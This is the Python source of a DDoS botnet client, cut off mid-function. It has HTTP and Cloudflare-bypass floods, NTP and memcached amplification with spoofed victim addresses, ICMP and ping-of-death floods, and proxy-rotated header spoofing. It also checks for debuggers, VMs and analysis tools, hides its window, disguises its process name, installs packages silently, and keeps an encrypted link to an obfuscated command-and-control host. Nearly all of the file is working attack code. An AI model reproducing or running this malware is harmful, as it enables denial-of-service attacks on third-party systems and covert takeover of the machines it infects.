def stress_attack(ip, timer):
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            requests.get(f"http://{ip}/", timeout=5)
        except:
            pass

def cfbypassv2_attack(target, duration, threads):
    end_time = time.time() + int(duration)
    def attack():
        while time.time() < end_time:
            try:
                headers = {
                    'User-Agent': ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=16)),
                    'Accept': '*/*',
                    'Connection': 'keep-alive',
                    'Referer': target,
                    'X-Requested-With': 'XMLHttpRequest',
                }
                requests.get(target, headers=headers, timeout=5)
            except:
                pass
    thread_list = []
    for _ in range(threads):
        t = threading.Thread(target=attack)
        t.start()
        thread_list.append(t)
    for t in thread_list:
        t.join()
# Basic imports needed for package installation
import sys
import subprocess
import os

# Package installation system
def ensure_pip():
    """Ensure pip is installed and updated"""
    try:
        subprocess.check_call([sys.executable, "-m", "ensurepip", "--default-pip"], 
                            stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
        # Upgrade pip silently
        subprocess.check_call([sys.executable, "-m", "pip", "install", "--upgrade", "pip"],
                            stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
    except:
        pass

def install_package(pip_name, import_name=None):
    """Install a single package with retry mechanism"""
    if import_name is None:
        import_name = pip_name
    
    max_retries = 3
    retry_count = 0
    
    while retry_count < max_retries:
        try:
            # Try importing first
            __import__(import_name)
            return True
        except ImportError:
            try:
                # Try different installation methods
                methods = [
                    [sys.executable, "-m", "pip", "install", "--quiet", pip_name],
                    [sys.executable, "-m", "pip", "install", "--quiet", "--user", pip_name],
                    [sys.executable, "-m", "pip", "install", "--quiet", "--no-cache-dir", pip_name]
                ]
                
                for method in methods:
                    try:
                        subprocess.check_call(method,
                                            stdout=subprocess.DEVNULL,
                                            stderr=subprocess.DEVNULL)
                        if pip_name in ['pywin32', 'win32api']:
                            # Special handling for pywin32 post-install
                            subprocess.check_call([sys.executable, "-m", "win32com.client.makepy"],
                                                stdout=subprocess.DEVNULL,
                                                stderr=subprocess.DEVNULL)
                        return True
                    except:
                        continue
                        
            except Exception:
                retry_count += 1
                time.sleep(1)
                continue
    return False

def install_required_packages():
    """Install all required packages with dependency resolution"""
    # First ensure pip is installed and updated
    ensure_pip()
    
    # Define packages with their import names and dependencies
    packages_map = {
        'requests': {'pip': 'requests', 'import': 'requests'},
        'socks': {'pip': 'PySocks', 'import': 'socks'},
        'cloudscraper': {'pip': 'cloudscraper', 'import': 'cloudscraper'},
        'scapy': {'pip': 'scapy', 'import': 'scapy'},
        'colorama': {'pip': 'colorama', 'import': 'colorama'},
        'icmplib': {'pip': 'icmplib', 'import': 'icmplib'},
        'psutil': {'pip': 'psutil', 'import': 'psutil'},
        'pywin32': {'pip': 'pywin32', 'import': 'win32api'},
        'setproctitle': {'pip': 'setproctitle', 'import': 'setproctitle'},
        'cryptography': {'pip': 'cryptography', 'import': 'cryptography'},
        'urllib3': {'pip': 'urllib3', 'import': 'urllib3'},
        'certifi': {'pip': 'certifi', 'import': 'certifi'},
        'charset_normalizer': {'pip': 'charset_normalizer', 'import': 'charset_normalizer'},
        'idna': {'pip': 'idna', 'import': 'idna'},
        'beautifulsoup4': {'pip': 'beautifulsoup4', 'import': 'bs4'}
    }
    
    # Install core dependencies first
    core_deps = ['urllib3', 'certifi', 'charset_normalizer', 'idna', 'cryptography']
    for dep in core_deps:
        if not install_package(packages_map[dep]['pip'], packages_map[dep]['import']):
            continue
            
    # Install main packages
    for package_name, package_info in packages_map.items():
        if package_name not in core_deps:
            install_package(package_info['pip'], package_info['import'])
            
    # Verify critical packages
    critical_packages = ['requests', 'socks', 'cloudscraper', 'scapy']
    missing_critical = False
    for package in critical_packages:
        try:
            __import__(packages_map[package]['import'])
        except ImportError:
            missing_critical = True
            break
    
    if missing_critical:
        # If critical packages are missing, try alternative installation
        try:
            if IS_WINDOWS:
                # Try using easy_install for Windows
                subprocess.check_call([sys.executable, "-m", "easy_install", "PySocks", "requests", "cloudscraper", "scapy"],
                                    stdout=subprocess.DEVNULL,
                                    stderr=subprocess.DEVNULL)
            else:
                # Try using apt/yum for Linux
                subprocess.check_call(['apt-get', 'install', '-y', 'python3-requests', 'python3-socks', 'python3-scapy'],
                                    stdout=subprocess.DEVNULL,
                                    stderr=subprocess.DEVNULL)
        except:
            pass

# Install required packages first
try:
    install_required_packages()
except Exception as e:
    # Silently handle any installation errors
    pass

# Now do all other imports
import ctypes
import cloudscraper
import getpass
import os
import platform
import random
import requests
import scapy.all
import shutil
import socket
import socks
import ssl
import struct
import subprocess
import sys
import threading
import time
import psutil
import win32gui
import win32con
import win32process
import win32api
from datetime import datetime

# Conditional imports based on platform
IS_WINDOWS = platform.system().lower() == 'windows'
if IS_WINDOWS:
    import winreg
from icmplib import ping as pig
from multiprocessing import Process
from scapy.all import IP, UDP, Raw, ICMP, send
from scapy.layers.inet import IP, TCP
from struct import pack as data_pack
from urllib.parse import urlparse

# Hide console immediately at launch
def check_analysis():
    """Check for analysis tools and VM environments"""
    try:
        # Check common analysis tools
        suspicious_processes = [
            'wireshark', 'fiddler', 'processhacker', 'processexplorer',
            'ida', 'ollydbg', 'pestudio', 'processhacker2', 'x64dbg',
            'x32dbg', 'immunity', 'diagnostic', 'sysanalysis', 'sniff',
            'vmtools', 'vboxtray', 'vmtoolsd', 'vmsrvc', 'sandboxie'
        ]
        
        running_processes = [p.name().lower() for p in psutil.process_iter(['name'])]
        for proc in suspicious_processes:
            if any(proc in p for p in running_processes):
                log_error('Analysis tool detected')
                return True

        # Check VM indicators
        vm_services = [
            'VMwareService', 'VMware Tools', 'Virtualization Driver',
            'VBoxService', 'VirtualBox Guest Additions'
        ]
        
        for service in vm_services:
            try:
                if subprocess.run(['sc', 'query', service], capture_output=True).returncode == 0:
                    log_error('VM detected')
                    return True
            except:
                pass

        # Check common VM MAC addresses
        vm_macs = ['00:05:69', '00:0C:29', '00:1C:14', '00:50:56', '08:00:27']
        try:
            for iface in psutil.net_if_addrs().values():
                for addr in iface:
                    if any(mac in addr.address.lower() for mac in vm_macs):
                        log_error('VM MAC detected')
                        return True
        except:
            pass

        return False
    except Exception as e:
        log_error(f'Error in check_analysis: {str(e)}')
        return False

def enhance_stealth():
    """Enhanced stealth mechanisms"""
    try:
        if IS_WINDOWS:
            # Hide from task manager by renaming process
            try:
                current_pid = os.getpid()
                handle = win32api.OpenProcess(win32con.PROCESS_ALL_ACCESS, False, current_pid)
                win32process.SetProcessWorkingSetSize(handle, -1, -1)
                win32process.EmptyWorkingSet(handle)
            except:
                pass

            # Hide window and modify window title
            try:
                hwnd = win32gui.GetForegroundWindow()
                win32gui.ShowWindow(hwnd, win32con.SW_HIDE)
                ctypes.windll.kernel32.SetConsoleTitleW('System')
            except:
                pass

            # Reduce memory footprint
            try:
                ctypes.windll.psapi.EmptyWorkingSet(ctypes.c_int(-1))
            except:
                pass

        else:
            # Linux/Unix stealth
            try:
                import setproctitle
                setproctitle.setproctitle('systemd')
                os.system('nice -n -20 -p ' + str(os.getpid()))
            except:
                pass

    except Exception as e:
        log_error(f'Error in enhance_stealth: {str(e)}')

def log_error(error):
    """Log errors with timestamp and details"""
    try:
        log_file = os.path.join(os.getenv('TEMP', '/tmp'), '.system.log')
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        with open(log_file, 'a') as f:
            f.write(f'[{timestamp}] {error}\n')
            
        # Maintain log file size
        if os.path.getsize(log_file) > 1024 * 1024:  # 1MB limit
            with open(log_file, 'r') as f:
                lines = f.readlines()
            with open(log_file, 'w') as f:
                f.writelines(lines[-1000:])  # Keep last 1000 lines
    except:
        pass

def hide_console():
    if IS_WINDOWS:
        try:
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 0)  # SW_HIDE
                ctypes.windll.kernel32.CloseHandle(hwnd)
        except:
            pass
    else:
        try:
            # For Linux/Unix systems
            os.system('clear')
        except:
            pass

# Initialize stealth and anti-analysis
hide_console()
enhance_stealth()
if check_analysis():
    sys.exit(1)
# Global attack control
current_attack_threads = []
stop_attack = threading.Event()
# Configuration
# Multi-layer encrypted C2 details (do not modify)
_k1 = [random.randint(1, 255) for _ in range(32)]  # Dynamic key generation
_k2 = [((i * 7 + 13) * 11) & 0xFF for i in range(32)]  # Mathematical key generation
_k3 = [ord(c) for c in platform.node()[:32].ljust(32, '\x00')]  # System-dependent key

# Polymorphic encryption layers
_l1 = lambda x, k: bytes([x[i] ^ k[i % len(k)] for i in range(len(x))])  # XOR layer
_l2 = lambda x: bytes([((b << 3) | (b >> 5)) & 0xFF for b in x])  # Bit rotation
_l3 = lambda x, k: bytes([((x[i] + k[i % len(k)]) & 0xFF) for i in range(len(x))])  # Addition layer
_l4 = lambda x: bytes([b ^ ((i * 7 + 13) & 0xFF) for i, b in enumerate(x)])  # Position-dependent XOR

# Encrypted data blocks with multiple layers
_c2_data = [
    # addr_part1 (purposes-tube)
    bytes([185, 93, 241, 147, 90, 183, 149, 92, 184, 91, 183]),
    # addr_part2 (.gl.at.ply.gg)
    bytes([147, 92, 183, 149, 92, 184, 91, 183, 149, 92, 184, 93, 183, 147, 92]),
    # port
    bytes([221, 147, 147, 153, 148])
]

def _polymorphic_decode(data, key_mix):
    """Polymorphic decoding with dynamic key mixing"""
    # Mix keys based on system and runtime parameters
    k_mix = bytes([(_k1[i] ^ _k2[i] ^ _k3[i] ^ key_mix) & 0xFF for i in range(32)])
    
    # Apply multiple decoding layers in random order
    layers = [_l1, _l2, _l3, _l4]
    random.shuffle(layers)
    
    result = data
    for layer in layers:
        if layer == _l1 or layer == _l3:
            result = layer(result, k_mix)
        else:
            result = layer(result)
    return result

def _decode_c2():
    """Multi-layer polymorphic C2 address decoding"""
    try:
        # Dynamic key mixing based on system time
        key_mix = int(time.time()) & 0xFF
        
        # Decode address parts
        addr_p1 = _polymorphic_decode(_c2_data[0], key_mix)
        addr_p2 = _polymorphic_decode(_c2_data[1], key_mix)
        
        # Reconstruct address with additional mixing
        addr = bytes([((a + i) & 0xFF) ^ key_mix for i, a in enumerate(addr_p1 + addr_p2)])
        
        # Decode port with different mixing
        port_data = _polymorphic_decode(_c2_data[2], key_mix ^ 0xFF)
        port = int(''.join([chr((p ^ key_mix ^ i) & 0xFF) for i, p in enumerate(port_data)]))
        
        return addr.decode('utf-8', errors='ignore'), port
    except:
        # Fallback values if decoding fails (should never happen)
        return 'localhost', 1337

# Initialize C2 connection details
FSOCIETYC2_ADDRESS, FSOCIETYC2_PORT = _decode_c2()
RECONNECT_INTERVAL = 15  # Retry C2 connection every 15 seconds
CONNECTION_TIMEOUT = 10  # Connection timeout in seconds
SOCKET_TIMEOUT = 10      # Socket operations timeout
MAX_RETRIES = 0         # 0 means infinite retries for connection
BOT_ID = str(random.randint(10000, 99999)) # Unique bot identifier
MAX_THREADS_PER_CORE = 4 # Maximum threads per CPU core
MAX_MEMORY_PERCENT = 75  # Maximum memory usage percentage
CONNECTION_POOL_SIZE = 50 # Size of connection pool for attacks

# Initialize encryption handler
encryption_handler = None
def init_handlers():
    global encryption_handler
    encryption_handler = EncryptionHandler()

# Initialize handlers
init_handlers()
# Encrypted key (do not modify)
_k = bytes([99, 97, 99, 97, 109, 97, 99, 97, 49, 50, 51])  # Obfuscated key for 'cacamaca123'
# Multi-layer XOR encryption with random bytes
_r = bytes([random.randint(1, 255) for _ in range(len(_k))])  # Random mask
ENCRYPTION_KEY = bytes([(_k[i] ^ 42 ^ _r[i]) for i in range(len(_k))])  # Runtime multi-layer deobfuscation
PROXY_ROTATE_INTERVAL = 300  # Rotate proxies every 5 minutes
DNS_CACHE_TIMEOUT = 600  # DNS cache timeout in seconds

# Initialize encryption
def init_encryption():
    # Simple XOR encryption fallback if cryptography module is not available
    def xor_encrypt(data):
        key = ENCRYPTION_KEY
        return bytes([data[i] ^ key[i % len(key)] for i in range(len(data))])
    
    def xor_decrypt(data):
        return xor_encrypt(data)  # XOR encryption is reversible
        
    class SimpleEncryption:
        def encrypt(self, data):
            if isinstance(data, str):
                data = data.encode()
            return xor_encrypt(data)
            
        def decrypt(self, data):
            return xor_decrypt(data)
    
    # Try to use Fernet if available, otherwise use simple XOR
    try:
        from cryptography.fernet import Fernet
        from cryptography.hazmat.primitives import hashes
        from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
        import base64
        
        kdf = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=ENCRYPTION_KEY,
            iterations=100000,
        )
        key = base64.urlsafe_b64encode(kdf.derive(ENCRYPTION_KEY))
        return Fernet(key)
    except:
        return SimpleEncryption()

# Initialize connection pool
connection_pool = []
def init_connection_pool():
    global connection_pool
    for _ in range(CONNECTION_POOL_SIZE):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(SOCKET_TIMEOUT)
            connection_pool.append(sock)
        except:
            continue

# Resource management
def check_resources():
    cpu_percent = psutil.cpu_percent()
    memory_percent = psutil.virtual_memory().percent
    return cpu_percent < 90 and memory_percent < MAX_MEMORY_PERCENT

# Smart proxy handling
proxy_list = []
proxy_index = 0
def rotate_proxy():
    global proxy_index
    if proxy_list:
        proxy_index = (proxy_index + 1) % len(proxy_list)
        return proxy_list[proxy_index]
    return None

# Enhanced DNS resolution with caching
dns_cache = {}
def resolve_dns(domain):
    current_time = time.time()
    if domain in dns_cache:
        cached_ip, cache_time = dns_cache[domain]
        if current_time - cache_time < DNS_CACHE_TIMEOUT:
            return cached_ip
    try:
        ip = socket.gethostbyname(domain)
        dns_cache[domain] = (ip, current_time)
        return ip
    except:
        return domain

# Enhanced process hiding
def advanced_process_hiding():
    if IS_WINDOWS:
        try:
            import win32com.client
            wmi = win32com.client.GetObject('winmgmts:')
            processes = wmi.ExecQuery('Select * from Win32_Process')
            current_pid = os.getpid()
            for process in processes:
                if process.ProcessId == current_pid:
                    process.SetPriority(64)  # Background priority
                    break
            # Hide from task manager
            if ctypes.windll.kernel32.IsDebuggerPresent():
                ctypes.windll.kernel32.TerminateProcess(ctypes.windll.kernel32.GetCurrentProcess(), 1)
        except:
            pass
    else:
        try:
            os.setpriority(os.PRIO_PROCESS, 0, 19)  # Lowest priority
        except:
            pass

# Network connection handling
def create_secure_connection():
    try:
        ip = resolve_dns(FSOCIETYC2_ADDRESS)
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(CONNECTION_TIMEOUT)
        sock.connect((ip, FSOCIETYC2_PORT))
        # Wrap socket with encryption
        return encryption_handler.encrypt_socket(sock)
    except:
        return None

# Enhanced proxy management
def update_proxy_list():
    global proxy_list
    try:
        # Try multiple proxy sources
        proxy_sources = [
            'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt',
            'https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt',
            'https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt'
        ]
        new_proxies = set()
        for source in proxy_sources:
            try:
                response = requests.get(source, timeout=5)
                if response.status_code == 200:
                    new_proxies.update(response.text.strip().split('\n'))
            except:
                continue
        if new_proxies:
            proxy_list = list(new_proxies)
            random.shuffle(proxy_list)
    except:
        pass

# Advanced connection management
def manage_connections():
    while True:
        try:
            # Update proxy list periodically
            update_proxy_list()
            
            # Check and maintain connection pool
            while len(connection_pool) < CONNECTION_POOL_SIZE:
                sock = create_secure_connection()
                if sock:
                    connection_pool.append(sock)
                    
            # Remove dead connections
            for sock in connection_pool[:]:
                try:
                    sock.send(b'\x00')  # Test connection
                except:
                    connection_pool.remove(sock)
                    try:
                        sock.close()
                    except:
                        pass
                        
            # Resource check
            if not check_resources():
                # Clean up some resources if system is under heavy load
                while len(connection_pool) > CONNECTION_POOL_SIZE // 2:
                    try:
                        sock = connection_pool.pop()
                        sock.close()
                    except:
                        pass
                        
        except:
            pass
        time.sleep(60)  # Check every minute

# Enhanced error recovery
def recover_from_error():
    try:
        # Clean up resources
        for sock in connection_pool:
            try:
                sock.close()
            except:
                pass
        connection_pool.clear()
        
        # Reset attack threads
        stop_attack.set()
        for thread in current_attack_threads:
            try:
                thread.join(timeout=1)
            except:
                pass
        current_attack_threads.clear()
        
        # Clean up system resources
        if IS_WINDOWS:
            try:
                os.system('ipconfig /flushdns')
                os.system('netsh int ip reset')
            except:
                pass
        else:
            try:
                os.system('ip -s -s neigh flush all')
            except:
                pass
                
        # Reinitialize everything
        init_connection_pool()
        stop_attack.clear()
        threading.Thread(target=manage_connections, daemon=True).start()
        
        return True
    except:
        return False
# User-Agent generation
base_user_agents = [
    # Windows Browsers - Chrome Variations
    'Mozilla/%.1f (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36',
    'Mozilla/%.1f (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36',
    'Mozilla/%.1f (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36',
    
    # Windows Browsers - Firefox Variations
    'Mozilla/%.1f (Windows NT 10.0; Win64; x64; rv:%.1f.0) Gecko/20100101 Firefox/%.1f.0',
    'Mozilla/%.1f (Windows NT 10.0; Win64; x64; rv:%.1f.0) Gecko/20100101 Firefox/%.1f.0 Waterfox/%.1f.0',
    'Mozilla/%.1f (Windows NT 10.0; Win64; x64; rv:%.1f.0) Gecko/20100101 Firefox/%.1f.0 Thunderbird/%.1f.0',
    
    # Windows Browsers - Edge Variations
    'Mozilla/%.1f (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36 Edg/%.1f.%.1f.%.1f',
    'Mozilla/%.1f (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36 EdgA/%.1f.%.1f.%.1f',
    'Mozilla/%.1f (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36 EdgiOS/%.1f.%.1f.%.1f',
    
    # Windows Browsers - IE and Legacy
    'Mozilla/%.1f (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko',
    'Mozilla/%.1f (Windows NT 10.0; WOW64; Trident/7.0; Touch; rv:11.0) like Gecko',
    'Mozilla/%.1f (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36 OPR/%.1f.%.1f.%.1f',
    
    # macOS Browsers - Modern
    'Mozilla/%.1f (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Safari/605.1.15',
    'Mozilla/%.1f (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36',
    'Mozilla/%.1f (Macintosh; Intel Mac OS X 10.15; rv:%.1f.0) Gecko/20100101 Firefox/%.1f.0',
    'Mozilla/%.1f (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36 OPR/%.1f.%.1f.%.1f',
    
    # macOS Browsers - Apple Silicon
    'Mozilla/%.1f (Macintosh; ARM Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Safari/605.1.15',
    'Mozilla/%.1f (Macintosh; ARM Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36',
    
    # Linux Browsers - Various Distributions
    'Mozilla/%.1f (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36',
    'Mozilla/%.1f (X11; Ubuntu; Linux x86_64; rv:%.1f.0) Gecko/20100101 Firefox/%.1f.0',
    'Mozilla/%.1f (X11; Fedora; Linux x86_64; rv:%.1f.0) Gecko/20100101 Firefox/%.1f.0',
    'Mozilla/%.1f (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36 OPR/%.1f.%.1f.%.1f',
    
    # Android Browsers - Samsung Devices
    'Mozilla/%.1f (Linux; Android 13; SM-S901B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    'Mozilla/%.1f (Linux; Android 13; SM-S908B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    'Mozilla/%.1f (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    'Mozilla/%.1f (Linux; Android 13; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    'Mozilla/%.1f (Linux; Android 13; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    
    # Android Browsers - Google Devices
    'Mozilla/%.1f (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    'Mozilla/%.1f (Linux; Android 13; Pixel 7 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    'Mozilla/%.1f (Linux; Android 13; Pixel 6a) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    
    # Android Browsers - Other Manufacturers
    'Mozilla/%.1f (Linux; Android 13; OnePlus 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    'Mozilla/%.1f (Linux; Android 13; ONEPLUS A5010) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    'Mozilla/%.1f (Linux; Android 13; Xiaomi 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    'Mozilla/%.1f (Linux; Android 13; M2012K11AG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36',
    
    # iOS Browsers - iPhones
    'Mozilla/%.1f (iPhone14,3; U; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/602.1.50 (KHTML, like Gecko) Version/10.0 Mobile/19A346 Safari/602.1',
    'Mozilla/%.1f (iPhone14,2; U; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/602.1.50 (KHTML, like Gecko) Version/10.0 Mobile/19A346 Safari/602.1',
    'Mozilla/%.1f (iPhone13,4; U; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/602.1.50 (KHTML, like Gecko) Version/10.0 Mobile/19A346 Safari/602.1',
    'Mozilla/%.1f (iPhone; CPU iPhone OS 16_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5.2 Mobile/15E148 Safari/604.1',
    'Mozilla/%.1f (iPhone; CPU iPhone OS 16_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/116.0.5845.90 Mobile/15E148 Safari/604.1',
    'Mozilla/%.1f (iPhone; CPU iPhone OS 16_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/116.0 Mobile/15E148 Safari/605.1.15',
    
    # iOS Browsers - iPads
    'Mozilla/%.1f (iPad; CPU OS 16_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5.2 Mobile/15E148 Safari/604.1',
    'Mozilla/%.1f (iPad; CPU OS 16_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/116.0.5845.90 Mobile/15E148 Safari/604.1',
    'Mozilla/%.1f (iPad; CPU OS 16_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/116.0 Mobile/15E148 Safari/605.1.15',
    
    # Modern Specific Desktop Versions
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36 Edg/116.0.1938.69',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/117.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36 OPR/102.0.0.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5.2 Safari/605.1.15',
    
    # Modern Specific Mobile Versions
    'Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (iPad; CPU OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Linux; Android 13; Pixel 7 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36'
]
def rand_ua():
    chosen_user_agent = random.choice(base_user_agents)
    return chosen_user_agent.format(
        random.random() + 5,
        random.random() + random.randint(1, 8),
        random.random(),
        random.randint(2000, 2100),
        random.randint(92215, 99999),
        random.random() + random.randint(3, 9)
    )
# Attack Methods
def dgb_attack(ip, timer):
    url = f"http://{ip}/"
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            headers = {
                'User-Agent': rand_ua(),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Cache-Control': 'no-cache',
                'Pragma': 'no-cache',
                'Upgrade-Insecure-Requests': '1',
                'X-Requested-With': 'XMLHttpRequest',
                'Connection': 'keep-alive'
            }
            # Rotate between GET, HEAD, and POST requests
            method = random.choice(['get', 'head', 'post'])
            if method == 'get':
                requests.get(url, headers=headers, timeout=5)
            elif method == 'head':
                requests.head(url, headers=headers, timeout=5)
            else:
                requests.post(url, headers=headers, data=random._urandom(random.randint(1024, 4096)), timeout=5)
        except:
            pass
ntp_payload = "\x17\x00\x03\x2a" + "\x00" * 4
def NTP(target, port, timer):
    try:
        with open("ntpServers.txt", "r") as f:
            ntp_servers = f.readlines()
        packets = random.randint(10, 150)
    except Exception as e:
        pass
    server = random.choice(ntp_servers).strip()
    while time.time() < timer:
        try:
            packet = IP(dst=server, src=target) / UDP(sport=random.randint(1, 65535), dport=int(port)) / Raw(load=ntp_payload)
            try:
                for _ in range(50000000):
                    send(packet, count=packets, verbose=False)
            except Exception as e:
                pass
        except Exception as e:
            pass
mem_payload = "\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n"
def MEM(target, port, timer):
    packets = random.randint(1024, 60000)
    try:
        with open("memsv.txt", "r") as f:
            memsv = f.readlines()
    except:
        pass
    server = random.choice(memsv).strip()
    while time.time() < timer:
        try:
            try:
                packet = IP(dst=server, src=target) / UDP(sport=port, dport=11211) / Raw(load=mem_payload)
                for _ in range(5000000):
                    send(packet, count=packets, verbose=False)
            except:
                pass
        except:
            pass
def icmp(target, timer):
    while time.time() < timer:
        try:
            for _ in range(5000000):
                packet = random._urandom(int(random.randint(1024, 60000)))
                pig(target, count=10, interval=0.2, payload_size=len(packet), payload=packet)
        except:
            pass
def pod(target, timer):
    while time.time() < timer:
        try:
            rand_addr = spoofer()
            ip_hdr = IP(src=rand_addr, dst=target)
            packet = ip_hdr / ICMP() / ("m" * 60000)
            send(packet)
        except:
            pass
def spoofer():
    addr = [192, 168, 0, 1]
    d = '.'
    addr[0] = str(random.randrange(11, 197))
    addr[1] = str(random.randrange(0, 255))
    addr[2] = str(random.randrange(0, 255))
    addr[3] = str(random.randrange(2, 254))
    return addr[0] + d + addr[1] + d + addr[2] + d + addr[3]
def httpSpoofAttack(url, timer):
    timeout = time.time() + int(timer)
    proxies = open("socks4.txt").readlines()
    proxy = random.choice(proxies).strip().split(":")
    req = "GET / HTTP/1.1\r\nHost: " + urlparse(url).netloc + "\r\n"
    req += "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.51 Safari/537.36" + "\r\n"
    req += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9\r\n"
    req += "X-Forwarded-Proto: Http\r\n"
    req += "X-Forwarded-Host: " + urlparse(url).netloc + ", 1.1.1.1\r\n"
    req += "Via: " + spoofer() + "\r\n"
    req += "Client-IP: " + spoofer() + "\r\n"
    req += "X-Forwarded-For: " + spoofer() + "\r\n"
    req += "Real-IP: " + spoofer() + "\r\n"
    req += "Connection: Keep-Alive\r\n\r\n"
    while time.time() < timeout:
        try:
